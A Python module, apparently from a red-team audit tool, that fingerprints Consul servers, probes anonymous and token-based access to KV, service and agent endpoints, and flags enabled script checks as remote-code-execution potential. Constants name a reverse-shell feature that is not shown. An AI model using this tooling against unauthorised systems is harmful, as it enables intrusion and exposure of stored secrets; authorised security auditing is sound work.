"""consul audit actions and compatibility helpers."""

from __future__ import annotations

import base64
import hmac
import ipaddress
import json
import secrets
import shlex
import shutil
import ssl
import subprocess
import threading
import time
import urllib.error
import urllib.parse
from collections.abc import Callable
from dataclasses import dataclass
from typing import Any

from ...clients.http_api import HttpApiClient, HttpClientConfig, format_http_authority, http_response_origin
from ...clients.http_session import HttpSessionPool
from ...clients.tls_cache import shared_client_ssl_context
from ...console import Console
from ...detection_io import DetectCall, DetectDelay, HttpRead, run_sync
from ...discovery_frontier import DiscoveryFrontier
from ...discovery_sources import SourceRead
from ...http_headers import http_auth_header_context
from ...json_stream import JSONPath, JSONScalarStream
from ...rendering import (
    BooleanColorRule,
    CountColorRule,
    format_count_value,
    render_colored_marker_line,
    render_tagged_detail_line,
)
from ...storage_discovery import DiscoveryCollector
from ...utils import (
    DEFAULT_MAX_NETWORK_HOSTS,
    as_dict,
    as_list,
    collect_scan_ports,
    collect_scan_targets,
    is_signature_compat_typeerror,
    utc_now_iso,
)

_CONSUL_TAG = "CONSUL"
_CONSUL_SCOPE_NAMES = ("kv", "services", "agents")
_CONSUL_REVSHELL_CHECK_ID_PREFIX = "rev-rp-"
_CONSUL_REVSHELL_CHECK_INTERVAL_SECONDS = 10
_CONSUL_REVSHELL_CHECK_TIMEOUT_SECONDS = 5
_CONSUL_REVSHELL_MIN_WAIT_SECONDS = 8.0
_CONSUL_REVSHELL_MAX_WAIT_SECONDS = 15.0
_CONSUL_REVSHELL_SCHEDULER_SLACK_SECONDS = 2.0
_CONNECTION_TIMEOUT_PREFIX = "connection timeout"
_CONNECTION_REFUSED_PREFIX = "connection refused"
_STAGE_DETECT_PROTOCOL = "detect_protocol"
_STAGE_AUTH_INFERENCE = "auth_inference_credentials"
_STAGE_ACCESS_CAPABILITIES = "access_capabilities"
_STAGE_DATA = "data"
_THREAD_LOCAL_DEBUG_EMIT = threading.local()
_THREAD_LOCAL_LIFECYCLE = threading.local()


@dataclass
class ConsulLifecycleState:
    scheme: str | None = None
    origin_scheme: str | None = None
    insecure: bool = False
    tls_auto_insecure: bool = False
    leader: str | None = None
    anonymous_scopes: dict[str, Any] | None = None
    anonymous_self: dict[str, Any] | None = None
    auth_scopes: dict[str, Any] | None = None
    auth_self: dict[str, Any] | None = None
    auth_identity: dict[str, Any] | None = None
    auth_headers: dict[str, str] | None = None
    deep_record: dict[str, Any] | None = None
    ca_file: str | None = None
    client_cert: str | None = None
    client_key: str | None = None
    preferred_scheme: str | None = None
    strict_scheme: bool = False
    http: HttpSessionPool | None = None
    host: str | None = None
    port: int | None = None
    base_path: str = ""
    discovery_collector: DiscoveryCollector | None = None

    def close(self) -> None:
        if self.http is not None:
            self.http.close()
            self.http = None


class _ConsulLifecycleReplay:
    def __init__(self, state: ConsulLifecycleState) -> None:
        self.state = state

    def __enter__(self) -> None:
        _THREAD_LOCAL_LIFECYCLE.state = self.state

    def __exit__(self, _exc_type: Any, _exc: Any, _tb: Any) -> None:
        try:
            delattr(_THREAD_LOCAL_LIFECYCLE, "state")
        except AttributeError:
            pass


def _limit_dump_items(items: list[Any] | None, limit: int | None) -> list[Any] | None:
    if items is None or limit is None:
        return items
    return items[:limit]


def _clip(text: str, width: int = 80) -> str:
    if len(text) <= width:
        return text
    if width <= 3:
        return text[:width]
    return text[: width - 3] + "..."


def _retry_delay(attempt_index: int) -> float:
    return min(1.50, 0.20 * (2**attempt_index))


def _get_thread_debug_emitter() -> Callable[[str], None] | None:
    callback = getattr(_THREAD_LOCAL_DEBUG_EMIT, "callback", None)
    if callable(callback):
        return callback
    return None


def _friendly_error_text(value: str) -> str:
    from ...utils import friendly_error_text

    return friendly_error_text(value, tls_hint="check --tls-ca")


def _friendly_error_from_exception(exc: BaseException) -> str:
    from ...utils import friendly_error_from_exception

    return friendly_error_from_exception(exc, tls_hint="check --tls-ca")


def _is_connection_timeout_fail_record(record: dict[str, Any]) -> bool:
    if str(record.get("status") or "") != "fail":
        return False
    error_text = str(record.get("error") or "").strip().lower()
    return bool(error_text) and (
        error_text.startswith(_CONNECTION_TIMEOUT_PREFIX) or error_text.startswith(_CONNECTION_REFUSED_PREFIX)
    )


def _is_tls_verify_error_text(value: str | None) -> bool:
    text = str(value or "").strip().lower()
    return "tls verification failed" in text or "certificate verify failed" in text or "self signed certificate" in text


def _ssl_context(*, use_https: bool, insecure: bool) -> ssl.SSLContext | None:
    if not use_https:
        return None
    return shared_client_ssl_context(insecure=insecure)


def _consul_headers(token: str | None, username: str | None, password: str | None) -> dict[str, str]:
    headers: dict[str, str] = {}
    if token:
        headers["X-Consul-Token"] = token
    if username is not None or password is not None:
        raw = f"{username or ''}:{password or ''}".encode()
        headers["Authorization"] = "Basic " + base64.b64encode(raw).decode("ascii")
    return headers


def _http_request(
    host: str,
    port: int,
    method: str,
    path: str,
    timeout: float,
    *,
    use_https: bool,
    insecure: bool,
    headers: dict[str, str] | None = None,
    body: bytes | None = None,
) -> tuple[int, bytes, dict[str, str], str | None]:
    return run_sync(
        _http_request_steps(
            host, port, method, path, timeout, use_https=use_https, insecure=insecure, headers=headers, body=body
        )
    )


def _http_request_steps(
    host: str,
    port: int,
    method: str,
    path: str,
    timeout: float,
    *,
    use_https: bool,
    insecure: bool,
    headers: dict[str, str] | None = None,
    body: bytes | None = None,
) -> Any:
    scheme = "https" if use_https else "http"
    replay = getattr(_THREAD_LOCAL_LIFECYCLE, "state", None)
    if isinstance(replay, ConsulLifecycleState):
        host = replay.host or str(host)
        port = replay.port or int(port)
        effective_state_scheme = replay.origin_scheme or replay.scheme
        if effective_state_scheme in {"http", "https"}:
            scheme = effective_state_scheme
            use_https = scheme == "https"
    parsed_path = urllib.parse.urlsplit(path)
    request_path = parsed_path.path or "/"
    if isinstance(replay, ConsulLifecycleState) and replay.base_path:
        if request_path != replay.base_path and not request_path.startswith(replay.base_path + "/"):
            request_path = replay.base_path + request_path
    url = urllib.parse.urlunsplit((scheme, format_http_authority(host, port), request_path, parsed_path.query, ""))
    request_headers = {
        "User-Agent": "RedPosture/1.0",
        "Accept": "application/json",
    }
    if headers:
        request_headers.update(headers)
    ca_file = replay.ca_file if use_https and isinstance(replay, ConsulLifecycleState) else None
    client_cert = replay.client_cert if use_https and isinstance(replay, ConsulLifecycleState) else None
    client_key = replay.client_key if use_https and isinstance(replay, ConsulLifecycleState) else None
    response_cap = 256 * 1024 if parsed_path.path in {"/v1/status/leader", "/v1/agent/self"} else 10 * 1024 * 1024
    discovery_collector = (
        replay.discovery_collector
        if isinstance(replay, ConsulLifecycleState) and parsed_path.path.startswith("/v1/kv/")
        else None
    )
    if discovery_collector is not None:
        remaining_time = discovery_collector.deadline - time.monotonic()
        response_cap = discovery_collector.cap(response_cap)
        if response_cap <= 0:
            return 0, b"", {}, "time_budget" if remaining_time <= 0 else "byte_budget"
        timeout = min(timeout, remaining_time)
    if isinstance(replay, ConsulLifecycleState) and replay.http is not None:
        response = yield HttpRead(
            replay.http,
            method,
            url,
            {
                "headers": request_headers,
                "body": body,
                "timeout": timeout,
                "response_size_cap": response_cap,
                "replay_safe": method.upper() in {"GET", "HEAD"},
            },
        )
    else:
        response = yield DetectCall(
            HttpApiClient(
                HttpClientConfig(
                    timeout=timeout,
                    insecure=bool(use_https and insecure),
                    ca_file=ca_file,
                    client_cert=client_cert,
                    client_key=client_key,
                    response_size_cap=response_cap,
                )
            ).request,
            (method, url),
            {"headers": request_headers, "body": body, "timeout": timeout},
        )
    if bool(getattr(response, "truncated", False)):
        if discovery_collector is not None:
            discovery_collector.partial("kv", "discover_max_bytes")
        return 0, b"", {}, "byte_budget" if discovery_collector is not None else "HTTP response exceeds limit"
    if response.error:
        return 0, b"", {}, _friendly_error_text(response.error)
    if discovery_collector is not None and not discovery_collector.charge(len(response.body)):
        return 0, b"", {}, "byte_budget"
    if isinstance(replay, ConsulLifecycleState):
        replay.origin_scheme, replay.host, replay.port = http_response_origin(
            response,
            fallback_scheme=scheme,
            fallback_host=host,
            fallback_port=port,
        )
        final_path = urllib.parse.urlsplit(str(getattr(response, "final_url", None) or "")).path
        if bool(getattr(response, "redirected", False)) and final_path.endswith(parsed_path.path):
            replay.base_path = final_path[: -len(parsed_path.path)].rstrip("/")
    return int(response.status), response.body, {str(k).lower(): str(v) for k, v in response.headers.items()}, None


def _request_with_tls_fallback(
    host: str,
    port: int,
    method: str,
    path: str,
    timeout: float,
    *,
    use_https: bool,
    insecure: bool,
    headers: dict[str, str] | None = None,
    body: bytes | None = None,
) -> tuple[int, bytes, dict[str, str], str | None, bool, bool]:
    return run_sync(
        _request_with_tls_fallback_steps(
            host, port, method, path, timeout, use_https=use_https, insecure=insecure, headers=headers, body=body
        )
    )


def _request_with_tls_fallback_steps(
    host: str,
    port: int,
    method: str,
    path: str,
    timeout: float,
    *,
    use_https: bool,
    insecure: bool,
    headers: dict[str, str] | None = None,
    body: bytes | None = None,
) -> Any:
    status, payload, resp_headers, error = yield DetectCall(
        _http_request,
        (host, port, method, path, timeout),
        {"use_https": use_https, "insecure": insecure, "headers": headers, "body": body},
    )
    return status, payload, resp_headers, error, insecure, False


def _decode_body_text(payload: bytes) -> str:
    return payload.decode("utf-8", errors="replace")


def _parse_json_bytes(payload: bytes) -> Any:
    return json.loads(payload.decode("utf-8", errors="replace"))


def _parse_consul_leader(payload: bytes) -> str | None:
    text = _decode_body_text(payload).strip()
    if not text:
        return None
    try:
        parsed = json.loads(text)
    except json.JSONDecodeError:
        parsed = text
    if isinstance(parsed, str):
        clean = parsed.strip().strip('"')
        return clean or None
    return None


def _looks_like_consul_payload(status: int, payload: bytes) -> bool:
    if status != 200:
        return False
    leader = _parse_consul_leader(payload)
    if leader is None:
        return False
    # Consul leader format is `host:port` (default port 8300). Require both parts
    # to be non-empty and the port to be a plausible TCP port so an arbitrary
    # HTTP catch-all returning JSON `":something"` cannot masquerade as Consul.
    host_part, sep, port_part = leader.rpartition(":")
    if not sep or not host_part or not port_part.isdigit():
        return False
    port_int = int(port_part)
    return 1 <= port_int <= 65535


def _looks_like_consul_peers_payload(status: int, payload: bytes) -> bool:
    if status != 200:
        return False
    try:
        peers = _parse_json_bytes(payload)
    except json.JSONDecodeError:
        return False
    if not isinstance(peers, list) or not peers:
        return False
    return all(isinstance(peer, str) and _looks_like_consul_payload(200, json.dumps(peer).encode()) for peer in peers)


def _has_consul_response_marker(headers: dict[str, str], payload: bytes) -> bool:
    del payload
    return any(str(key).lower().startswith("x-consul-") for key in headers)


def _looks_like_consul_members_payload(status: int, payload: bytes) -> bool:
    if status != 200:
        return False
    try:
        members = _parse_json_bytes(payload)
    except json.JSONDecodeError:
        return False
    if not isinstance(members, list) or not members:
        return False
    for member in members:
        if not isinstance(member, dict):
            return False
        tags = member.get("Tags")
        if (
            isinstance(member.get("Name"), str)
            and bool(member["Name"])
            and isinstance(member.get("Addr"), str)
            and bool(member["Addr"])
            and type(member.get("Port")) is int
            and 1 <= member["Port"] <= 65535
            and type(member.get("Status")) is int
            and isinstance(tags, dict)
            and tags.get("role") in {"consul", "node"}
            and isinstance(tags.get("dc"), str)
            and isinstance(tags.get("build"), str)
        ):
            return True
    return False


def _looks_like_consul_self_payload(status: int, payload: bytes) -> bool:
    if status != 200:
        return False
    try:
        agent = _parse_json_bytes(payload)
    except json.JSONDecodeError:
        return False
    if not isinstance(agent, dict):
        return False
    config, member = agent.get("Config"), agent.get("Member")
    if not isinstance(config, dict) or not isinstance(member, dict):
        return False
    if not all(isinstance(config.get(key), str) and config[key] for key in ("Version", "Datacenter", "NodeName")):
        return False
    if not _looks_like_consul_members_payload(200, json.dumps([member]).encode()):
        return False
    # Nomad shares leader/peers APIs. Require the Consul member schema and
    # agreement with the same agent's stable Config fields, not a generic 200.
    return member["Name"] == config["NodeName"] and member["Tags"]["dc"] == config["Datacenter"]


def _consul_get_json_any(
    host: str,
    port: int,
    path: str,
    timeout: float,
    *,
    use_https: bool,
    insecure: bool,
    headers: dict[str, str] | None = None,
) -> tuple[int, Any, str | None, bool, bool]:
    return run_sync(
        _consul_get_json_any_steps(host, port, path, timeout, use_https=use_https, insecure=insecure, headers=headers)
    )


def _consul_get_json_any_steps(
    host: str,
    port: int,
    path: str,
    timeout: float,
    *,
    use_https: bool,
    insecure: bool,
    headers: dict[str, str] | None = None,
) -> Any:
    status, payload, _resp_headers, error, effective_insecure, tls_auto = yield DetectCall(
        _request_with_tls_fallback,
        (host, port, "GET", path, timeout),
        {"use_https": use_https, "insecure": insecure, "headers": headers},
    )
    if error:
        return status, None, error, effective_insecure, tls_auto
    if not payload:
        return status, None, None, effective_insecure, tls_auto
    try:
        return status, _parse_json_bytes(payload), None, effective_insecure, tls_auto
    except json.JSONDecodeError:
        return status, _decode_body_text(payload), None, effective_insecure, tls_auto


def _probe_consul_scheme(
    host: str, port: int, timeout: float, *, preferred_scheme: str | None = None, allow_scheme_fallback: bool = True
) -> tuple[bool, str | None, bool, bool, str | None, str | None]:
    return run_sync(
        _probe_consul_scheme_steps(
            host, port, timeout, preferred_scheme=preferred_scheme, allow_scheme_fallback=allow_scheme_fallback
        )
    )


def _probe_consul_scheme_steps(
    host: str, port: int, timeout: float, *, preferred_scheme: str | None = None, allow_scheme_fallback: bool = True
) -> Any:
    replay = getattr(_THREAD_LOCAL_LIFECYCLE, "state", None)
    if isinstance(replay, ConsulLifecycleState) and replay.scheme is not None:
        return True, replay.scheme, replay.insecure, replay.tls_auto_insecure, replay.leader, None
    requested_insecure = bool(replay.insecure) if isinstance(replay, ConsulLifecycleState) else False
    normalized_scheme = str(preferred_scheme or "").strip().lower()
    if normalized_scheme in {"http", "https"} and allow_scheme_fallback:
        alternate = "https" if normalized_scheme == "http" else "http"
        preferred_schemes = [normalized_scheme, alternate]
    elif normalized_scheme in {"http", "https"}:
        preferred_schemes = [normalized_scheme]
    else:
        preferred_schemes = ["https", "http"] if port in {8501, 18501, 28501} else ["http", "https"]
    last_error: str | None = None

    for scheme in preferred_schemes:
        if isinstance(replay, ConsulLifecycleState):
            # A syntactically valid response is not yet proof of Consul. Reset
            # the candidate origin until the service-specific payload checks
            # below accept it; redirects reached by this candidate may then
            # replace these values.
            replay.origin_scheme = scheme
            replay.host = str(host)
            replay.port = int(port)
        status, payload, response_headers, error, effective_insecure, tls_auto = yield DetectCall(
            _request_with_tls_fallback,
            (host, port, "GET", "/v1/status/leader", timeout),
            {"use_https": scheme == "https", "insecure": requested_insecure},
        )
        if error:
            last_error = error
            continue
        if _looks_like_consul_payload(status, payload):
            peer_status, peer_payload, peer_headers, peer_error, peer_insecure, peer_tls_auto = yield DetectCall(
                _request_with_tls_fallback,
                (host, port, "GET", "/v1/status/peers", timeout),
                {"use_https": scheme == "https", "insecure": effective_insecure},
            )
            peers_confirmed = peer_error is None and _looks_like_consul_peers_payload(peer_status, peer_payload)
            if (
                peer_error is None
                and peer_status in {401, 403}
                and _has_consul_response_marker(peer_headers, peer_payload)
            ):
                peers_confirmed = True
            has_marker = _has_consul_response_marker(response_headers, payload) or _has_consul_response_marker(
                peer_headers, peer_payload
            )
            if peers_confirmed and not has_marker:
                (
                    member_status,
                    member_payload,
                    member_headers,
                    member_error,
                    member_insecure,
                    member_tls_auto,
                ) = yield DetectCall(
                    _request_with_tls_fallback,
                    (host, port, "GET", "/v1/agent/members", timeout),
                    {"use_https": scheme == "https", "insecure": peer_insecure},
                )
                has_marker = member_error is None and (
                    _looks_like_consul_members_payload(member_status, member_payload)
                    or _has_consul_response_marker(member_headers, member_payload)
                )
                if has_marker:
                    peer_insecure = member_insecure
                    peer_tls_auto = peer_tls_auto or member_tls_auto
                else:
                    (
                        self_status,
                        self_payload,
                        _self_headers,
                        self_error,
                        self_insecure,
                        self_tls_auto,
                    ) = yield DetectCall(
                        _request_with_tls_fallback,
                        (host, port, "GET", "/v1/agent/self", timeout),
                        {"use_https": scheme == "https", "insecure": member_insecure},
                    )
                    has_marker = self_error is None and _looks_like_consul_self_payload(self_status, self_payload)
                    if has_marker:
                        peer_insecure = self_insecure
                        peer_tls_auto = peer_tls_auto or member_tls_auto or self_tls_auto
            if peers_confirmed and has_marker:
                effective_scheme = scheme
                if isinstance(replay, ConsulLifecycleState) and replay.origin_scheme:
                    effective_scheme = replay.origin_scheme
                return (
                    True,
                    effective_scheme,
                    peer_insecure,
                    tls_auto or peer_tls_auto,
                    _parse_consul_leader(payload),
                    None,
                )
            last_error = peer_error or f"unconfirmed Consul peers response status={peer_status}"
            continue
        if status in {401, 403}:
            if _has_consul_response_marker(response_headers, payload):
                effective_scheme = scheme
                if isinstance(replay, ConsulLifecycleState) and replay.origin_scheme:
                    effective_scheme = replay.origin_scheme
                return True, effective_scheme, effective_insecure, tls_auto, None, None
        if status not in {404, 400}:
            last_error = f"unexpected status={status}"

    return False, None, False, False, None, last_error or "connection failed"


def _unauthorized_status(status: int | None) -> bool:
    return status in {401, 403}


def _count_kv_keys(payload: Any) -> int | None:
    if isinstance(payload, list) and all(isinstance(item, str) for item in payload):
        return len(payload)
    return None


def _count_services(payload: Any) -> int | None:
    if isinstance(payload, dict) and all(
        isinstance(tags, list) and all(isinstance(tag, str) for tag in tags) for tags in payload.values()
    ):
        return sum(1 for _ in payload)
    return None


def _count_agents(payload: Any) -> int | None:
    if isinstance(payload, list) and all(isinstance(item, dict) for item in payload):
        return len(payload)
    return None


def _count_health_checks(payload: Any) -> int | None:
    if isinstance(payload, list):
        return sum(1 for item in payload if isinstance(item, dict))
    return None


def _scope_probe(
    host: str,
    port: int,
    path: str,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None = None,
    count_fn: Callable[[Any], int | None],
) -> dict[str, Any]:
    return run_sync(
        _scope_probe_steps(
            host, port, path, timeout, scheme=scheme, insecure=insecure, headers=headers, count_fn=count_fn
        )
    )


def _scope_probe_steps(
    host: str,
    port: int,
    path: str,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None = None,
    count_fn: Callable[[Any], int | None],
) -> Any:
    status, payload, error, effective_insecure, tls_auto = yield DetectCall(
        _consul_get_json_any,
        (host, port, path, timeout),
        {"use_https": scheme == "https", "insecure": insecure, "headers": headers},
    )
    result: dict[str, Any] = {
        "status": status,
        "ok": None,
        "count": None,
        "error": None,
        "tls_auto_insecure": tls_auto,
        "insecure_effective": effective_insecure,
    }
    if error:
        result["error"] = error
        return result
    if status == 200:
        result["count"] = count_fn(payload)
        if result["count"] is not None:
            result["ok"] = True
        else:
            result["error"] = "invalid resource response"
        return result
    if _unauthorized_status(status):
        result["ok"] = False
        result["error"] = "Unauthorized" if status == 401 else "Forbidden"
        return result
    body_text = str(payload or "")
    result["error"] = body_text or f"unexpected status={status}"
    return result


def _extract_consul_version(agent_self_payload: Any) -> str | None:
    if not isinstance(agent_self_payload, dict):
        return None
    for top_key in ("Config", "DebugConfig"):
        section = agent_self_payload.get(top_key)
        if isinstance(section, dict):
            for ver_key in ("Version", "version"):
                raw = section.get(ver_key)
                if isinstance(raw, str) and raw.strip():
                    return raw.strip()
    return None


def _find_bool_recursive(value: Any, key: str) -> bool | None:
    target = key.lower()
    if isinstance(value, dict):
        for k, v in value.items():
            if str(k).lower() == target:
                if isinstance(v, bool):
                    return v
                if isinstance(v, str):
                    lower_v = v.strip().lower()
                    if lower_v in {"true", "false"}:
                        return lower_v == "true"
            found = _find_bool_recursive(v, key)
            if found is not None:
                return found
    elif isinstance(value, list):
        for item in value:
            found = _find_bool_recursive(item, key)
            if found is not None:
                return found
    return None


def _extract_script_check_flags(agent_self_payload: Any) -> tuple[bool | None, bool | None]:
    # These flags describe the agent's effective runtime configuration.  The
    # same names may occur in the unrelated Node Meta map; never let metadata
    # order decide whether Consul's script-check execution surface is enabled.
    runtime_config = agent_self_payload.get("DebugConfig") if isinstance(agent_self_payload, dict) else None
    if not isinstance(runtime_config, dict):
        return None, None
    local = runtime_config.get("EnableLocalScriptChecks")
    remote = runtime_config.get("EnableRemoteScriptChecks")
    return local if type(local) is bool else None, remote if type(remote) is bool else None


def _script_check_rce_potential(local: bool | None, remote: bool | None) -> bool | None:
    """Unreadable configuration cannot rule out the active execution surface."""
    if local is False or remote is False:
        return False
    return True if local is True and remote is True else None


def _prepare_auth_cache(state: ConsulLifecycleState, headers: dict[str, str]) -> None:
    if state.auth_headers != headers:
        state.auth_scopes = None
        state.auth_self = None
        state.auth_identity = None
        state.deep_record = None
        state.auth_headers = dict(headers)


def _agent_self_probe(
    host: str, port: int, timeout: float, *, scheme: str, insecure: bool, headers: dict[str, str] | None = None
) -> dict[str, Any]:
    return run_sync(_agent_self_probe_steps(host, port, timeout, scheme=scheme, insecure=insecure, headers=headers))


def _agent_self_probe_steps(
    host: str, port: int, timeout: float, *, scheme: str, insecure: bool, headers: dict[str, str] | None = None
) -> Any:
    replay = getattr(_THREAD_LOCAL_LIFECYCLE, "state", None)
    if isinstance(replay, ConsulLifecycleState):
        if headers:
            _prepare_auth_cache(replay, headers)
        cached = replay.auth_self if headers else replay.anonymous_self
        if cached is not None:
            return dict(cached)
    status, payload, error, effective_insecure, tls_auto = yield DetectCall(
        _consul_get_json_any,
        (host, port, "/v1/agent/self", timeout),
        {"use_https": scheme == "https", "insecure": insecure, "headers": headers},
    )
    result: dict[str, Any] = {
        "status": status,
        "ok": None,
        "error": None,
        "version": None,
        "local_script_checks": None,
        "remote_script_checks": None,
        "payload": payload if isinstance(payload, dict) else None,
        "tls_auto_insecure": tls_auto,
        "insecure_effective": effective_insecure,
    }
    if isinstance(replay, ConsulLifecycleState) and headers:
        replay.auth_self = result
    if error:
        result["error"] = error
        return result
    if status != 200 or not isinstance(payload, dict):
        if _unauthorized_status(status):
            result["ok"] = False
            result["error"] = "Unauthorized" if status == 401 else "Forbidden"
        else:
            detail = _consul_error_detail_text(payload)
            result["error"] = f"unexpected status={status}" + (f"; {detail}" if detail else "")
        return result
    result["ok"] = True
    result["version"] = _extract_consul_version(payload)
    local, remote = _extract_script_check_flags(payload)
    result["local_script_checks"] = local
    result["remote_script_checks"] = remote
    return result


def _acl_token_self_probe(
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str],
) -> dict[str, Any]:
    """Validate the supplied token against Consul's identity endpoint."""

    replay = getattr(_THREAD_LOCAL_LIFECYCLE, "state", None)
    if isinstance(replay, ConsulLifecycleState):
        _prepare_auth_cache(replay, headers)
    if isinstance(replay, ConsulLifecycleState) and replay.auth_identity is not None and replay.auth_headers == headers:
        return dict(replay.auth_identity)
    status, payload, error, effective_insecure, tls_auto = _consul_get_json_any(
        host,
        port,
        "/v1/acl/token/self",
        timeout,
        use_https=(scheme == "https"),
        insecure=insecure,
        headers=headers,
    )
    result: dict[str, Any] = {
        "status": status,
        "ok": None,
        "error": None,
        "accessor_id": None,
        "description": None,
        "local": None,
        "tls_auto_insecure": tls_auto,
        "insecure_effective": effective_insecure,
    }
    header_context = http_auth_header_context(headers)
    returned_secret = payload.get("SecretID") if isinstance(payload, dict) else None
    supplied_secret = next((v for k, v in headers.items() if k.lower() == "x-consul-token"), None)
    matching_identity = (
        status == 200
        and not error
        and isinstance(returned_secret, str)
        and isinstance(supplied_secret, str)
        and hmac.compare_digest(returned_secret.encode(), supplied_secret.encode())
    )
    if not header_context.matches_intended_credentials and not matching_identity:
        result["error"] = (
            "submitted token is replaced or confounded by custom HTTP authentication headers: "
            + ", ".join(header_context.custom_header_names)
            + f"; GET /v1/acl/token/self status={status}"
            + (f"; {error}" if error else "")
        )
        if status == 200 and isinstance(payload, dict):
            result["request_identity"] = {key: payload.get(key) for key in ("AccessorID", "Description", "Local")}
        return result
    if error:
        result["error"] = error
        return result
    if status == 200 and isinstance(payload, dict):
        accessor_id = payload.get("AccessorID")
        if isinstance(accessor_id, str) and accessor_id.strip():
            # A public/redacted identity object may have an AccessorID for
            # every arbitrary input. Native token-self returns its SecretID:
            # require that link instead of accepting a readable object alone.
            secret = payload.get("SecretID")
            candidate = next((v for k, v in headers.items() if k.lower() == "x-consul-token"), None)
            if (
                not isinstance(secret, str)
                or not isinstance(candidate, str)
                or not hmac.compare_digest(secret.encode(), candidate.encode())
            ):
                result["error"] = "token-self SecretID missing or did not match the submitted token"
                return result
            result["ok"] = True
            result["accessor_id"] = accessor_id.strip()
            description = payload.get("Description")
            result["description"] = description if isinstance(description, str) else None
            local = payload.get("Local")
            result["local"] = local if isinstance(local, bool) else None
            return result
        result["ok"] = None
        result["error"] = "unexpected token identity response"
        return result
    # /acl/token/self requires no ACL privileges. Consul's own missing-token
    # response is therefore proof of rejection; a generic 403 (for example
    # from a proxy) is not. Keep the match deliberately narrow.
    missing_token = isinstance(payload, str) and payload.strip().lower() == "token does not exist: acl not found"
    result["ok"] = False if status in {401, 403} and missing_token else None
    if status in {401, 403} and missing_token:
        result["error"] = "Consul ACL token not found"
    elif status == 401 and isinstance(payload, str) and payload.strip().lower() == "acl support disabled":
        result["error"] = "Consul ACL support disabled; token identity cannot be verified"
    elif _unauthorized_status(status):
        result["error"] = "Unauthorized" if status == 401 else "Forbidden"
    else:
        detail = _consul_error_detail_text(payload)
        result["error"] = f"unexpected status={status}" + (f"; {detail}" if detail else "")
    return result


def _consul_access_matrix(
    host: str, port: int, timeout: float, *, scheme: str, insecure: bool, headers: dict[str, str] | None = None
) -> dict[str, Any]:
    return run_sync(_consul_access_matrix_steps(host, port, timeout, scheme=scheme, insecure=insecure, headers=headers))


def _consul_access_matrix_steps(
    host: str, port: int, timeout: float, *, scheme: str, insecure: bool, headers: dict[str, str] | None = None
) -> Any:
    replay = getattr(_THREAD_LOCAL_LIFECYCLE, "state", None)
    if isinstance(replay, ConsulLifecycleState):
        if headers:
            _prepare_auth_cache(replay, headers)
        cached = replay.auth_scopes if headers else replay.anonymous_scopes
        if cached is not None:
            return dict(cached)
    probes = {
        "kv": (
            yield DetectCall(
                _scope_probe,
                (host, port, "/v1/kv/?keys&recurse", timeout),
                {"scheme": scheme, "insecure": insecure, "headers": headers, "count_fn": _count_kv_keys},
            )
        ),
        "services": (
            yield DetectCall(
                _scope_probe,
                (host, port, "/v1/catalog/services", timeout),
                {"scheme": scheme, "insecure": insecure, "headers": headers, "count_fn": _count_services},
            )
        ),
        "agents": (
            yield DetectCall(
                _scope_probe,
                (host, port, "/v1/agent/members", timeout),
                {"scheme": scheme, "insecure": insecure, "headers": headers, "count_fn": _count_agents},
            )
        ),
    }
    if isinstance(replay, ConsulLifecycleState) and headers:
        replay.auth_scopes = probes
    return probes


def _all_scopes_ok(scopes: dict[str, Any]) -> bool:
    return all((scopes.get(name) or {}).get("ok") is True for name in _CONSUL_SCOPE_NAMES)


def _any_scope_ok(scopes: dict[str, Any]) -> bool:
    return any(bool((scopes.get(name) or {}).get("ok")) for name in _CONSUL_SCOPE_NAMES)


def _basic_credential_verdict(
    anonymous_scopes: dict[str, Any],
    authenticated_scopes: dict[str, Any],
    anonymous_self: dict[str, Any],
    authenticated_self: dict[str, Any],
) -> bool | None:
    """A Basic pair proves access only when it opens a previously denied Consul endpoint."""

    if http_auth_header_context().custom_header_names:
        return None
    for name in _CONSUL_SCOPE_NAMES:
        anonymous = anonymous_scopes.get(name) or {}
        authenticated = authenticated_scopes.get(name) or {}
        if (
            anonymous.get("ok") is False
            and _unauthorized_status(anonymous.get("status"))
            and authenticated.get("ok") is True
        ):
            return True
    if (
        anonymous_self.get("ok") is False
        and _unauthorized_status(anonymous_self.get("status"))
        and authenticated_self.get("ok") is True
    ):
        return True
    return None


def _no_scopes_ok(scopes: dict[str, Any]) -> bool:
    return all(not bool((scopes.get(name) or {}).get("ok")) for name in _CONSUL_SCOPE_NAMES)


def _scope_counts_suffix(scopes: dict[str, Any]) -> str:
    parts: list[str] = []
    for name in _CONSUL_SCOPE_NAMES:
        entry = scopes.get(name) or {}
        parts.append(f"({name}:{format_count_value(entry.get('count'))})")
    return " ".join(parts)


def _detect_scope_counts_suffix(scopes: dict[str, Any]) -> str:
    """Compact anonymous inventory for the primary detection line."""
    labels = (("kv", "kv"), ("services", "services"), ("agents", "agent"))
    return " ".join(
        f"({label}:{format_count_value((scopes.get(scope) or {}).get('count'))})" for scope, label in labels
    )


def _all_scope_counts_zero(scopes: dict[str, Any]) -> bool:
    for name in _CONSUL_SCOPE_NAMES:
        entry = scopes.get(name) or {}
        count = entry.get("count")
        if type(count) is not int or count != 0:
            return False
    return True


def _anonymous_acl_denied_with_filtered_empty(record: dict[str, Any], scopes: dict[str, Any]) -> bool:
    anon_self_ok = record.get("anonymous_self_ok")
    anon_self_error = str(record.get("anonymous_self_error") or "").strip().lower()
    if anon_self_ok is not False:
        return False
    if not anon_self_error:
        return False
    if not any(token in anon_self_error for token in ("permission denied", "forbidden", "unauthorized")):
        return False
    return _all_scope_counts_zero(scopes)


def _auth_required_from_scopes(record: dict[str, Any], scopes: dict[str, Any]) -> bool | None:
    """Auth is required for the checked scope set only with a known denial.

    All scopes must be confirmed readable to claim anonymous full access. A
    missing or failed response cannot stand in for an authentication challenge.
    """
    if http_auth_header_context().custom_header_names or record.get("http_auth_context"):
        return None
    if _anonymous_acl_denied_with_filtered_empty(record, scopes):
        return True
    if any((scopes.get(name) or {}).get("ok") is False for name in _CONSUL_SCOPE_NAMES):
        return True
    return False if _all_scopes_ok(scopes) else None


def _custom_header_scope_fields(
    anonymous_scopes: dict[str, Any],
    anonymous_self: dict[str, Any],
    auth_scopes: dict[str, Any],
    auth_headers: dict[str, str],
    auth_mode: str | None,
    auth_valid: bool | None,
) -> dict[str, Any]:
    context = http_auth_header_context(auth_headers)
    if not context.custom_header_names:
        return {}
    reason = "anonymous probes carry custom HTTP authentication headers: " + ", ".join(context.custom_header_names)
